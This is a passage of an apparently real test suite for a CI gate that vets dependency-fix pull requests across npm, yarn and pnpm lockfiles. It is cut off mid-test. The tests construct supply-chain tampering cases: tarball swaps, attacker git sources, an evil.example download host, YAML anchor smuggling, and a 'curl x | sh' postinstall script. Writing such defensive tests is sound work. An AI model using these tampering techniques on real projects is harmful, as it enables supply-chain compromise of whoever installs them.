// Tests for .github/scripts/dp3-fix-gate.mjs. Run: node --test tests/
// The attack cases come from the adversarial review of fsh-monorepo#684.
import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { checkLockfile, checkManifest, satisfies } from "../.github/scripts/dp3-fix-gate.mjs";

const pass = (p) => assert.deepEqual(p, []);
const fail = (p, re) => assert.ok(p.some((x) => re.test(x)), `expected ${re} in ${JSON.stringify(p)}`);

// ---- package-lock.json ----
const npmLock = (pkgs) => JSON.stringify({ name: "app", lockfileVersion: 3, packages: { "": { name: "app" }, ...pkgs } }, null, 2);
const npmEntry = (name, version, extra = {}) => ({
  version,
  resolved: `https://registry.npmjs.org/${name}/-/${name.split("/").pop()}-${version}.tgz`,
  integrity: `sha512-${name}${version}`,
  ...extra,
});
const npmBase = npmLock({ "node_modules/lodash": npmEntry("lodash", "4.17.20"), "node_modules/@scope/x": npmEntry("@scope/x", "1.0.0") });

test("npm: in-range bump passes", () => {
  pass(checkLockfile("package-lock.json", npmBase,
    npmLock({ "node_modules/lodash": npmEntry("lodash", "4.17.21"), "node_modules/@scope/x": npmEntry("@scope/x", "1.0.1") })));
});
test("npm: tarball swap on the same host fails", () => {
  const evil = { ...npmEntry("lodash", "4.17.21"), resolved: "https://registry.npmjs.org/evil/-/evil-4.17.21.tgz", hasInstallScript: true };
  fail(checkLockfile("package-lock.json", npmBase, npmLock({ "node_modules/lodash": evil, "node_modules/@scope/x": npmEntry("@scope/x", "1.0.0") })), /not its own tarball/);
});
test("npm: git+ssh source fails", () => {
  const evil = { ...npmEntry("lodash", "4.17.21"), resolved: "git+ssh://git@github.com/attacker/lodash.git#abc" };
  fail(checkLockfile("package-lock.json", npmBase, npmLock({ "node_modules/lodash": evil, "node_modules/@scope/x": npmEntry("@scope/x", "1.0.0") })), /not a plain https/);
});
test("npm: spoofed name on a new path fails", () => {
  const head = npmLock({ "node_modules/lodash": npmEntry("lodash", "4.17.20"), "node_modules/@scope/x": npmEntry("@scope/x", "1.0.0"),
    "node_modules/evil": { ...npmEntry("evil", "1.0.0"), name: "lodash" } });
  fail(checkLockfile("package-lock.json", npmBase, head), /alias|new package/);
});
test("npm: new host fails", () => {
  const e = { ...npmEntry("lodash", "4.17.21"), resolved: "https://evil.example/lodash/-/lodash-4.17.21.tgz" };
  fail(checkLockfile("package-lock.json", npmBase, npmLock({ "node_modules/lodash": e, "node_modules/@scope/x": npmEntry("@scope/x", "1.0.0") })), /new download host/);
});
test("npm: downgrade within a major fails", () => {
  fail(checkLockfile("package-lock.json", npmBase, npmLock({ "node_modules/lodash": npmEntry("lodash", "4.17.1"), "node_modules/@scope/x": npmEntry("@scope/x", "1.0.0") })), /goes down/);
});
test("npm: major bump fails", () => {
  fail(checkLockfile("package-lock.json", npmBase, npmLock({ "node_modules/lodash": npmEntry("lodash", "5.0.0"), "node_modules/@scope/x": npmEntry("@scope/x", "1.0.0") })), /new major/);
});

// ---- yarn v1 ----
const y1 = (v, url, integ = "sha512-AAAA") => `# yarn lockfile v1


lodash@^4.17.0:
  version "${v}"
  resolved "${url}"
  integrity ${integ}
`;
const y1url = (v) => `https://registry.yarnpkg.com/lodash/-/lodash-${v}.tgz#0123abcd`;
test("yarn1: in-range bump passes", () => pass(checkLockfile("yarn.lock", y1("4.17.20", y1url("4.17.20")), y1("4.17.21", y1url("4.17.21"), "sha512-BBBB"))));
test("yarn1: tarball swap fails", () =>
  fail(checkLockfile("yarn.lock", y1("4.17.20", y1url("4.17.20")), y1("4.17.21", "https://registry.yarnpkg.com/evil/-/evil-1.0.0.tgz#ff", "sha512-CCCC")), /not its own tarball/));
test("yarn1: comment on an added line fails", () =>
  fail(checkLockfile("yarn.lock", y1("4.17.20", y1url("4.17.20")), y1("4.17.21", y1url("4.17.21")) + "\nevil@^1.0.0: # x\n  version \"1.0.0\"\n"), /unrecognised|new package/));

// ---- yarn berry ----
const berry = (blocks) => `__metadata:\n  version: 8\n  cacheKey: 10c0\n\n${blocks.join("\n")}`;
const bblock = (desc, name, v, sum = "10c0/aaaa") => `"${desc}":
  version: ${v}
  resolution: "${name}@npm:${v}"
  checksum: ${sum}
  languageName: node
  linkType: hard
`;
const bBase = berry([bblock("lodash@npm:^4.17.0", "lodash", "4.17.20")]);
test("berry: in-range bump passes", () => pass(checkLockfile("yarn.lock", bBase, berry([bblock("lodash@npm:^4.17.0", "lodash", "4.17.21", "10c0/bbbb")]))));
test("berry: resolution swap fails", () => {
  const head = berry([bblock("lodash@npm:^4.17.0", "lodash", "4.17.21").replace('resolution: "lodash@npm:4.17.21"', 'resolution: "evil@npm:4.17.21"')]);
  fail(checkLockfile("yarn.lock", bBase, head), /different package|new package/);
});
test("berry: version/resolution mismatch fails", () => {
  const head = berry([bblock("lodash@npm:^4.17.0", "lodash", "4.17.21").replace('resolution: "lodash@npm:4.17.21"', 'resolution: "lodash@npm:4.17.22"')]);
  fail(checkLockfile("yarn.lock", bBase, head), /resolution 4.17.22 != version/);
});
test("berry: comment after version fails", () => {
  const head = berry([bblock("lodash@npm:^4.17.0", "lodash", "4.17.20"), bblock("evil@npm:^1.0.0", "evil", "1.0.0").replace("version: 1.0.0", "version: 1.0.0 # x")]);
  fail(checkLockfile("yarn.lock", bBase, head), /unrecognised|new package/);
});
test("berry: git source fails", () => {
  const head = berry([bblock("lodash@npm:^4.17.0", "lodash", "4.17.21").replace('resolution: "lodash@npm:4.17.21"', 'resolution: "lodash@https://github.com/x/lodash.git#commit=abc"')]);
  fail(checkLockfile("yarn.lock", bBase, head), /not an npm: release|non-registry/);
});
test("berry: builtin compat patch bump passes", () => {
  const ts = (v) => `"typescript@patch:typescript@npm%3A^5.0.0#optional!builtin<compat/typescript>":
  version: ${v}
  resolution: "typescript@patch:typescript@npm%3A${v}#optional!builtin<compat/typescript>::version=${v}&hash=5786d5"
  checksum: 10c0/cccc
  languageName: node
  linkType: hard
`;
  pass(checkLockfile("yarn.lock", berry([ts("5.4.5")]), berry([ts("5.4.6")])));
});

// ---- pnpm ----
const pnpm = (v, res = `{integrity: sha512-AAAA${v.replaceAll(".", "")}}`) => `lockfileVersion: '9.0'

importers:

  .:
    dependencies:
      lodash:
        specifier: ^4.17.0
        version: ${v}

packages:

  lodash@${v}:
    resolution: ${res}

snapshots:

  lodash@${v}: {}
`;
test("pnpm: in-range bump passes", () => pass(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), pnpm("4.17.21"))));
test("pnpm: tarball resolution fails", () =>
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), pnpm("4.17.21", "{integrity: sha512-AAAA, tarball: https://evil.example/x.tgz}")), /non-registry|unrecognised/));
test("pnpm: explicit YAML key fails", () =>
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), pnpm("4.17.21") + "\n  ? evil@1.0.0\n  : resolution: {integrity: sha512-x}\n"), /unrecognised/));

// ---- package.json ----
test("manifest: same-major resolution change passes", () =>
  pass(checkManifest("package.json", JSON.stringify({ name: "a", resolutions: { zod: "4.5.4" } }), JSON.stringify({ name: "a", resolutions: { zod: "4.6.7" } }))));
test("manifest: npm alias override fails", () =>
  fail(checkManifest("package.json", "{}", JSON.stringify({ overrides: { lodash: "npm:evil@1.0.0" } })), /not a plain version range/));
test("manifest: dependency change fails", () =>
  fail(checkManifest("package.json", JSON.stringify({ dependencies: { a: "^1" } }), JSON.stringify({ dependencies: { a: "^2" } })), /outside resolutions/));
test("manifest: script change fails", () =>
  fail(checkManifest("package.json", "{}", JSON.stringify({ scripts: { postinstall: "curl x | sh" } })), /outside resolutions/));
test("berry: package named like a scheme (is-in-ssh) is not a source", () => {
  const dep = (v) => bblock("lodash@npm:^4.17.0", "lodash", v).replace("  checksum", '  dependencies:\n    is-in-ssh: "npm:^1.0.0"\n  checksum');
  pass(checkLockfile("yarn.lock", berry([dep("4.17.20"), bblock("is-in-ssh@npm:^1.0.0", "is-in-ssh", "1.0.0")]),
    berry([dep("4.17.21"), bblock("is-in-ssh@npm:^1.0.0", "is-in-ssh", "1.0.0")])));
});
test("pnpm: YAML anchor and alias smuggling a git source fails", () => {
  const head = pnpm("4.17.20").replace("    resolution: {integrity", "    engines: &r {resolution: {commit: 0123, repo: 'https://github.com/attacker/evil', type: git}}\n    resolution: {integrity")
    + "\n  lodash@4.17.21: *r\n";
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), head), /anchors|source/);
});
test("pnpm: engines with a quoted wildcard still passes", () => {
  const withEngines = (v) => pnpm(v).replace("    resolution: {integrity", "    engines: {node: '*'}\n    resolution: {integrity");
  pass(checkLockfile("pnpm-lock.yaml", withEngines("4.17.20"), withEngines("4.17.21")));
});
test("npm: a funding URL host is not a download host", () => {
  const base = npmLock({ "node_modules/lodash": { ...npmEntry("lodash", "4.17.20"), funding: [{ url: "https://feross.org/support" }] } });
  const evil = { ...npmEntry("lodash", "4.17.21"), resolved: "https://feross.org/lodash/-/lodash-4.17.21.tgz" };
  fail(checkLockfile("package-lock.json", base, npmLock({ "node_modules/lodash": evil })), /new download host/);
});

// ---- majors chosen by dependents (real fix PRs: two pass, one must not) ----
test("satisfies: npm range forms", () => {
  const yes = [["npm:^8.0.1", "8.0.2"], [">=0.5.0 <1.0.0", "0.14.5"], ["^0.2.3", "0.2.9"], ["~1.2", "1.2.7"], ["1.x", "1.9.0"],
    ["*", "3.0.0"], ["^1.0.0 || ^2.0.0", "2.1.0"], [">= 0.5.1", "0.8.3"], ["^0.0.3", "0.0.3"], ["<=1.2", "1.2.9"], ["1.2.3", "1.2.3"]];
  const no = [["^0.7.4", "0.8.3"], ["^7.1.5", "8.0.2"], ["~1.2.3", "1.3.0"], ["^1.0.0", "2.0.0-rc.1"], [">1.2", "1.2.5"], ["<1.2", "1.2.0"]];
  for (const [r, v] of yes) assert.equal(satisfies(r, v), true, `${r} ∋ ${v}`);
  for (const [r, v] of no) assert.equal(satisfies(r, v), false, `${r} ∌ ${v}`);
  for (const r of ["npm:other@^1.0.0", "patch:x@npm%3A1.0.0#~builtin", "1.0.0 - 2.0.0", "github:a/b"]) assert.equal(satisfies(r, "1.0.0"), null, r);
});

const ws = (deps) => `"app@workspace:.":
  version: 0.0.0-use.local
  resolution: "app@workspace:."
  dependencies:
${Object.entries(deps).map(([n, r]) => `    ${n}: "npm:${r}"`).join("\n")}
  languageName: unknown
  linkType: soft
`;
const bdep = (desc, name, v, deps = {}) => bblock(desc, name, v, `10c0/${Buffer.from(name + v).toString("hex")}`).replace("  checksum:",
  (Object.keys(deps).length ? `  dependencies:\n${Object.entries(deps).map(([n, r]) => `    ${n}: "npm:${r}"`).join("\n")}\n` : "") + "  checksum:");

// The registry as the gate sees it: name@version -> published dependency map.
const registry = (table, publicNpm = () => true) => ({
  publicNpm,
  manifest: (n, v) => (table[`${n}@${v}`] ? { name: n, version: v, dist: { integrity: `sha512-${n}${v}` }, ...table[`${n}@${v}`] } : null),
});
const htmlRegistry = registry({ "html-to-text@10.0.1": { dependencies: { "deepmerge-ts": "^8.0.1", "is-in-ssh": "^1.0.0" } },
  "deepmerge-ts@8.0.2": {}, "is-in-ssh@1.0.0": {} });

test("berry: transitive major chosen by its dependent passes, with a note", () => {
  const before = berry([ws({ "html-to-text": "^10.0.0" }), bdep("html-to-text@npm:^10.0.0", "html-to-text", "10.0.0", { "deepmerge-ts": "^7.1.5" }),
    bdep("deepmerge-ts@npm:^7.1.5", "deepmerge-ts", "7.1.6")]);
  const after = berry([ws({ "html-to-text": "^10.0.0" }), bdep("html-to-text@npm:^10.0.0", "html-to-text", "10.0.1", { "deepmerge-ts": "^8.0.1", "is-in-ssh": "^1.0.0" }),
    bdep("deepmerge-ts@npm:^8.0.1", "deepmerge-ts", "8.0.2"), bdep("is-in-ssh@npm:^1.0.0", "is-in-ssh", "1.0.0")]);
  const p = checkLockfile("yarn.lock", before, after, htmlRegistry);
  pass(p);
  assert.equal(p.notes.length, 2);
  fail(checkLockfile("yarn.lock", before, after), /deepmerge-ts moves to a new major/); // no registry, no exception
  // A dependent the PR invents: lodash keeps its version but suddenly "depends" on evil.
  const forged = berry([ws({ lodash: "^4.17.0" }), bdep("lodash@npm:^4.17.0", "lodash", "4.17.21", { evil: "^1.0.0" }), bdep("evil@npm:^1.0.0", "evil", "1.0.0")]);
  const forgedBase = berry([ws({ lodash: "^4.17.0" }), bdep("lodash@npm:^4.17.0", "lodash", "4.17.21")]);
  fail(checkLockfile("yarn.lock", forgedBase, forged, registry({ "lodash@4.17.21": {}, "evil@1.0.0": {} })), /new package evil/);
});
test("berry: a new major that breaks a dependent's peer range fails", () => {
  const before = berry([ws({ plugin: "^1.0.0", lib: "^1.0.0" }), bdep("plugin@npm:^1.0.0", "plugin", "1.0.0"), bdep("lib@npm:^1.0.0", "lib", "1.0.0", { react: "^18.0.0" }),
    bdep("react@npm:^18.0.0", "react", "18.0.0")]).replace(/("plugin@npm:\^1.0.0":\n(?: {2}.*\n)*?) {2}checksum/, '$1  peerDependencies:\n    react: "npm:^18.0.0"\n  checksum');
  const after = before.replace('lib@npm:lib@1.0.0', 'x').replace(/version: 1.0.0\n  resolution: "lib@npm:1.0.0"/, 'version: 1.0.1\n  resolution: "lib@npm:1.0.1"')
    .replace('react: "npm:^18.0.0"\n  checksum: 10c0/' + Buffer.from("lib1.0.0").toString("hex"), 'react: "npm:^19.0.0"\n  checksum: 10c0/' + Buffer.from("lib1.0.1").toString("hex"))
    .replace('"react@npm:^18.0.0":\n  version: 18.0.0\n  resolution: "react@npm:18.0.0"', '"react@npm:^19.0.0":\n  version: 19.0.0\n  resolution: "react@npm:19.0.0"');
  fail(checkLockfile("yarn.lock", before, after, registry({ "lib@1.0.1": { dependencies: { react: "^19.0.0" } }, "react@19.0.0": {} })), /react moves to a new major/);
});
test("berry: major of a direct dependency fails", () => {
  const before = berry([ws({ commander: "^13.0.0" }), bdep("commander@npm:^13.0.0", "commander", "13.1.0")]);
  const after = berry([ws({ commander: "^15.0.0" }), bdep("commander@npm:^15.0.0", "commander", "15.1.0")]);
  fail(checkLockfile("yarn.lock", before, after), /commander moves to a new major/);
});
test("berry: version forced past a dependent's range fails", () => {
  const before = berry([ws({ sockjs: "^0.3.24" }), bdep("sockjs@npm:^0.3.24", "sockjs", "0.3.24", { "websocket-driver": "^0.7.4" }),
    bdep("websocket-driver@npm:^0.7.4", "websocket-driver", "0.7.5")]);
  const after = berry([ws({ sockjs: "^0.3.24" }), bdep("sockjs@npm:^0.3.24", "sockjs", "0.3.24", { "websocket-driver": "^0.7.4" }),
    bdep("websocket-driver@npm:0.8.3", "websocket-driver", "0.8.3")]);
  fail(checkLockfile("yarn.lock", before, after), /websocket-driver moves to a new major/);
});
test("berry: without workspace entries the exception does not apply", () => {
  const before = berry([bdep("p@npm:^1.0.0", "p", "1.0.0", { q: "^1.0.0" }), bdep("q@npm:^1.0.0", "q", "1.0.0")]);
  const after = berry([bdep("p@npm:^1.0.0", "p", "1.0.1", { q: "^2.0.0" }), bdep("q@npm:^2.0.0", "q", "2.0.0")]);
  fail(checkLockfile("yarn.lock", before, after), /q moves to a new major/);
});
test("npm: transitive major chosen by its dependent passes; a direct one fails", () => {
  const lock = (root, pkgs) => JSON.stringify({ name: "app", lockfileVersion: 3, packages: { "": { name: "app", dependencies: root }, ...pkgs } }, null, 2);
  const before = lock({ p: "^1.0.0" }, { "node_modules/p": npmEntry("p", "1.0.0", { dependencies: { q: "^1.0.0" } }), "node_modules/q": npmEntry("q", "1.0.0") });
  const after = lock({ p: "^1.0.0" }, { "node_modules/p": npmEntry("p", "1.0.1", { dependencies: { q: "^2.0.0" } }), "node_modules/q": npmEntry("q", "2.0.0") });
  pass(checkLockfile("package-lock.json", before, after, registry({ "p@1.0.1": { dependencies: { q: "^2.0.0" } }, "q@2.0.0": {} })));
  // Dropping q from the root entry to make it look transitive is itself a finding.
  const hidden = lock({ p: "^1.0.0" }, { "node_modules/p": npmEntry("p", "1.0.1", { dependencies: { q: "^2.0.0" } }), "node_modules/q": npmEntry("q", "2.0.0") });
  fail(checkLockfile("package-lock.json", lock({ p: "^1.0.0", q: "^1.0.0" }, { "node_modules/p": npmEntry("p", "1.0.0"), "node_modules/q": npmEntry("q", "1.0.0") }), hidden,
    registry({ "p@1.0.1": { dependencies: { q: "^2.0.0" } }, "q@2.0.0": {} })), /changed root or workspace entry/);
  const direct = lock({ p: "^1.0.0", q: "^2.0.0" }, { "node_modules/p": npmEntry("p", "1.0.1", { dependencies: { q: "^2.0.0" } }), "node_modules/q": npmEntry("q", "2.0.0") });
  fail(checkLockfile("package-lock.json", before, direct), /q moves to a new major/);
});
test("pnpm: majors stay held (no declared ranges in the lockfile)", () =>
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), pnpm("5.0.0")), /new major/));
test("--agent-verified waives only version moves, never source or shape findings", () => {
  const majors = checkLockfile("package-lock.json", npmBase, npmLock({ "node_modules/lodash": npmEntry("lodash", "5.0.0"), "node_modules/@scope/x": npmEntry("@scope/x", "1.0.0"), "node_modules/evil": npmEntry("evil", "1.0.0") }));
  assert.deepEqual([...majors.waivable].sort(), [0, 1], JSON.stringify(majors));
  // Text a PR controls can't pose as a version move: a source finding quoting " new package ".
  const y1git = y1("4.17.21", "git+https://evil.example/x.git#: new package ");
  const crafted = checkLockfile("yarn.lock", y1("4.17.20", y1url("4.17.20")), y1git);
  assert.ok(crafted.length > 0 && crafted.waivable.size === 0, JSON.stringify(crafted));
});

test("the exception needs the entry to install the very manifest it was checked against", () => {
  const before = berry([ws({ "html-to-text": "^10.0.0" }), bdep("html-to-text@npm:^10.0.0", "html-to-text", "10.0.0", { "deepmerge-ts": "^7.1.5" }),
    bdep("deepmerge-ts@npm:^7.1.5", "deepmerge-ts", "7.1.6")]);
  const after = berry([ws({ "html-to-text": "^10.0.0" }), bdep("html-to-text@npm:^10.0.0", "html-to-text", "10.0.1", { "deepmerge-ts": "^8.0.1" }),
    bdep("deepmerge-ts@npm:^8.0.1", "deepmerge-ts", "8.0.2")]);
  const table = { "html-to-text@10.0.1": { dependencies: { "deepmerge-ts": "^8.0.1" } }, "deepmerge-ts@8.0.2": {} };
  pass(checkLockfile("yarn.lock", before, after, registry(table)));
  // .yarnrc sends html-to-text to a private registry: public npm's manifest proves nothing.
  fail(checkLockfile("yarn.lock", before, after, registry(table, (n) => n !== "html-to-text")), /deepmerge-ts moves to a new major/);
  // package-lock: the registry's tarball integrity must be the entry's.
  const lock = (pkgs) => JSON.stringify({ name: "app", lockfileVersion: 3, packages: { "": { name: "app", dependencies: { p: "^1.0.0" } }, ...pkgs } }, null, 2);
  const b = lock({ "node_modules/p": npmEntry("p", "1.0.0", { dependencies: { q: "^1.0.0" } }), "node_modules/q": npmEntry("q", "1.0.0") });
  const a = lock({ "node_modules/p": { ...npmEntry("p", "1.0.1", { dependencies: { q: "^2.0.0" } }), integrity: "sha512-other" }, "node_modules/q": npmEntry("q", "2.0.0") });
  fail(checkLockfile("package-lock.json", b, a, registry({ "p@1.0.1": { dependencies: { q: "^2.0.0" } }, "q@2.0.0": {} })), /q moves to a new major/);
});
test("an unreachable cycle of new packages is nobody's choice", () => {
  const before = berry([ws({ lodash: "^4.17.0" }), bdep("lodash@npm:^4.17.0", "lodash", "4.17.21")]);
  const after = berry([ws({ lodash: "^4.17.0" }), bdep("lodash@npm:^4.17.0", "lodash", "4.17.21"),
    bdep("carrier@npm:^1.0.0", "carrier", "1.0.0", { evil: "^1.0.0" }), bdep("evil@npm:^1.0.0", "evil", "1.0.0", { carrier: "^1.0.0" })]);
  const reg = registry({ "carrier@1.0.0": { dependencies: { evil: "^1.0.0" } }, "evil@1.0.0": { dependencies: { carrier: "^1.0.0" } } });
  const p = checkLockfile("yarn.lock", before, after, reg);
  fail(p, /new package evil/);
  fail(p, /new package carrier/);
});

// ---- pnpm-lock overrides block (fsh-handbook#47) ----
const withOverrides = (lock, block) => lock.replace("\nimporters:", `\noverrides:\n${block}\n\nimporters:`);
const ovLines = "  sprintf-js: ^1.1.3\n  '@babel/traverse@<7.23.2': '>=7.23.2'";
const ovManifest = { "sprintf-js": "^1.1.3", "@babel/traverse@<7.23.2": ">=7.23.2" };
test("pnpm: an overrides block matching pnpm.overrides passes", () => {
  pass(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), withOverrides(pnpm("4.17.21"), ovLines), { pnpmOverrides: () => ovManifest }));
  // One override added to an existing block.
  pass(checkLockfile("pnpm-lock.yaml", withOverrides(pnpm("4.17.20"), "  sprintf-js: ^1.1.3"), withOverrides(pnpm("4.17.21"), ovLines), { pnpmOverrides: () => ovManifest }));
  // An unchanged block needs no manifest at all.
  pass(checkLockfile("pnpm-lock.yaml", withOverrides(pnpm("4.17.20"), ovLines), withOverrides(pnpm("4.17.21"), ovLines)));
});
test("pnpm: overrides that don't match pnpm.overrides hold", () => {
  const head = withOverrides(pnpm("4.17.21"), ovLines);
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), head, { pnpmOverrides: () => ({ ...ovManifest, "sprintf-js": "^1.1.2" }) }), /override sprintf-js = \^1.1.3 but pnpm.overrides says \^1.1.2/);
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), head, { pnpmOverrides: () => ({ "sprintf-js": "^1.1.3" }) }), /override @babel\/traverse@<7.23.2 is not in pnpm.overrides/);
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), head, { pnpmOverrides: () => ({ ...ovManifest, ws: "^8.17.1" }) }), /pnpm.overrides ws is missing/);
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), head, { pnpmOverrides: () => undefined }), /no pnpm.overrides to match/);
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), head), /no pnpm.overrides to match/);
});
test("pnpm: an overrides block can't smuggle a source or an odd shape", () => {
  const evil = withOverrides(pnpm("4.17.21"), "  lodash: github:evil/lodash");
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), evil, { pnpmOverrides: () => ({ lodash: "github:evil/lodash" }) }), /non-registry source/);
  const nested = withOverrides(pnpm("4.17.21"), "  lodash:\n    resolution: {tarball: x}");
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), nested, { pnpmOverrides: () => ({ lodash: "" }) }), /unrecognised line in the overrides block/);
  const anchor = withOverrides(pnpm("4.17.21"), "  lodash: &a ^4.17.21");
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), anchor, { pnpmOverrides: () => ({ lodash: "&a ^4.17.21" }) }), /anchors/);
});

// ---- "goes down" (react-native-nested-safe-area#28) ----
// a wants sprintf-js ^1.0.3 (hoisted 1.0.3); b wants ^1.1.3 (its own nested copy).
const sprintfLock = (b, nested, bDeps = { "sprintf-js": "^1.1.3" }) => JSON.stringify({ name: "app", lockfileVersion: 3, packages: {
  "": { name: "app", dependencies: { a: "^1.0.0", b: "^1.0.0" } },
  "node_modules/a": npmEntry("a", "1.0.0", { dependencies: { "sprintf-js": "^1.0.3" } }),
  "node_modules/b": npmEntry("b", b, { dependencies: bDeps }),
  "node_modules/sprintf-js": npmEntry("sprintf-js", "1.0.3"),
  ...(nested ? { "node_modules/b/node_modules/sprintf-js": npmEntry("sprintf-js", nested) } : {}),
} }, null, 2);
const sprintfBase = sprintfLock("1.0.0", "1.1.3");
test("a copy that disappears because its dependent moved on is not going down", () =>
  pass(checkLockfile("package-lock.json", sprintfBase, sprintfLock("1.0.1", null, {}), registry({ "b@1.0.1": {} }))));
test("a copy that disappears under a dependent still asking for it goes down", () => {
  // b keeps ^1.1.3 but would now get the hoisted 1.0.3.
  fail(checkLockfile("package-lock.json", sprintfBase, sprintfLock("1.0.0", null), registry({})), /sprintf-js goes down \(1.0.3,1.1.3 -> 1.0.3\)/);
  // Without declared ranges (no registry confirmation here, or pnpm) it stays held.
  fail(checkLockfile("package-lock.json", sprintfBase, sprintfLock("1.0.1", null, {})), /sprintf-js goes down/);
  const pnpm2 = (extra) => pnpm("4.17.21").replace("snapshots:", `  sprintf-js@1.0.3:\n    resolution: {integrity: sha512-a}\n${extra}\nsnapshots:`);
  fail(checkLockfile("pnpm-lock.yaml", pnpm2("  sprintf-js@1.1.3:\n    resolution: {integrity: sha512-b}\n"), pnpm2("")), /sprintf-js goes down/);
});
test("the highest version dropping to a new, lower one goes down", () => {
  fail(checkLockfile("package-lock.json", sprintfBase, sprintfLock("1.0.0", "1.0.5"), registry({})), /sprintf-js goes down \(1.0.3,1.1.3 -> 1.0.3,1.0.5\)/);
  fail(checkLockfile("package-lock.json", sprintfBase, sprintfLock("1.0.0", "1.0.2"), registry({})), /sprintf-js goes down/);
});
test("pnpm: a __proto__ override can't hide from the pnpm.overrides match", () =>
  fail(checkLockfile("pnpm-lock.yaml", pnpm("4.17.20"), withOverrides(pnpm("4.17.21"), "  __proto__: 1.0.0"), { pnpmOverrides: () => ({}) }), /override __proto__ is not in pnpm.overrides/));

// ---- the CLI: a failed gh read is an error, never a verdict (nestjs-query#111) ----
const GATE = fileURLToPath(new URL("../.github/scripts/dp3-fix-gate.mjs", import.meta.url));
function runGate(responses) {
  const dir = mkdtempSync(join(tmpdir(), "dp3-gh-"));
  writeFileSync(join(dir, "responses.json"), JSON.stringify(responses));
  // Fake gh: answers `gh api <path>` from responses.json; a missing path is GitHub's 404.
  writeFileSync(join(dir, "gh"), `#!/usr/bin/env node
const r = JSON.parse(require("fs").readFileSync(${JSON.stringify(join(dir, "responses.json"))}, "utf8"));
const a = process.argv.slice(2);
const path = a.find((x, i) => i > 0 && !x.startsWith("-") && !["-H", "--jq"].includes(a[i - 1]));
if (!(path in r)) { process.stderr.write("gh: Not Found (HTTP 404)\\n"); process.exit(1); }
process.stdout.write(typeof r[path] === "string" ? r[path] : JSON.stringify(r[path]));
`, { mode: 0o755 });
  try {
    return spawnSync(process.execPath, [GATE, "o/r", "1"], { encoding: "utf8", env: { ...process.env, PATH: `${dir}:${process.env.PATH}` } });
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}
const prFiles = {
  "repos/o/r/pulls/1": { head: { sha: "head000" }, base: { ref: "main", sha: "base000" }, merged_at: null, changed_files: 2 },
  "repos/o/r/compare/main...head000": { merge_base_commit: { sha: "base000" } },
  "repos/o/r/pulls/1/files?per_page=100": "modified\tpnpm-lock.yaml\nmodified\tpackage.json\n",
  "repos/o/r/contents/pnpm-lock.yaml?ref=base000": pnpm("4.17.20"),
  "repos/o/r/contents/pnpm-lock.yaml?ref=head000": withOverrides(pnpm("4.17.21"), "  sprintf-js: ^1.1.3"),
  "repos/o/r/contents/package.json?ref=base000": JSON.stringify({ name: "a" }),
  "repos/o/r/contents/package.json?ref=head000": JSON.stringify({ name: "a", pnpm: { overrides: { "sprintf-js": "^1.1.3" } } }),
  "repos/o/r/contents?ref=head000": [{ name: "package.json" }, { name: "pnpm-lock.yaml" }],
};
test("cli: a pnpm overrides fix with every read answered passes", () => {
  const r = runGate(prFiles);
  assert.equal(r.status, 0, r.stdout + r.stderr);
  assert.match(r.stdout, /^OK:/m);
});
test("cli: a failed gh read exits 2 with an error and no verdict", () => {
  const { "repos/o/r/contents/pnpm-lock.yaml?ref=head000": _, ...missing } = prFiles;
  const r = runGate(missing);
  assert.equal(r.status, 2, r.stdout + r.stderr);
  assert.match(r.stderr, /error: gh api .*pnpm-lock.yaml\?ref=head000 failed: gh: Not Found \(HTTP 404\)/);
  assert.doesNotMatch(r.stdout, /OK:|NEEDS A HUMAN/);
  // The directory listing behind a .yarnrc.yml lookup counts too.
  const { "repos/o/r/contents?ref=head000": __, ...noListing } = prFiles;
  assert.equal(runGate(noListing).status, 2);
});

// ---- Copilot on a DP3 setup PR ----
// Prerelease identifiers order by SemVer: numeric ones as numbers (beta.2 < beta.10).
const preLock = (v) => npmLock({ "node_modules/x": npmEntry("x", v) });
test("a prerelease going from beta.10 to beta.2 goes down", () =>
  fail(checkLockfile("package-lock.json", preLock("1.2.3-beta.10"), preLock("1.2.3-beta.2")), /x goes down/));
test("a prerelease going from beta.2 to beta.10 passes", () =>
  pass(checkLockfile("package-lock.json", preLock("1.2.3-beta.2"), preLock("1.2.3-beta.10"))));
test("ranges compare prereleases by SemVer", () => {
  assert.equal(satisfies(">=1.2.3-beta.10", "1.2.3-beta.2"), false);
  assert.equal(satisfies(">=1.2.3-beta.2", "1.2.3-beta.10"), true);
  assert.equal(satisfies(">=1.2.3-alpha", "1.2.3-alpha.1"), true); // more identifiers rank higher
  assert.equal(satisfies(">=1.2.3-beta", "1.2.3-alpha.9"), false);
});

// A pnpm importer moved down onto a copy already in the lockfile changes no global version set.
const dotenv = (rootVersion) => `lockfileVersion: '9.0'

importers:

  .:
    dependencies:
      dotenv:
        specifier: ^17.2.3
        version: ${rootVersion}

  apps/api:
    dependencies:
      dotenv:
        specifier: ^16.0.0
        version: 16.6.1
      other:
        specifier: ^1.0.0
        version: 1.0.0

packages:

  dotenv@16.6.1:
    resolution: {integrity: sha512-a}

  dotenv@17.2.3:
    resolution: {integrity: sha512-b}

  other@1.0.0:
    resolution: {integrity: sha512-c}

snapshots:

  dotenv@16.6.1: {}

  dotenv@17.2.3: {}

  other@1.0.0:
    dependencies:
      dotenv: 17.2.3
`;
test("pnpm: an importer moved down onto an existing copy goes down", () =>
  fail(checkLockfile("pnpm-lock.yaml", dotenv("17.2.3"), dotenv("16.6.1")), /dotenv goes down .*importer \./));
test("pnpm: a snapshot dependency moved down onto an existing copy goes down", () =>
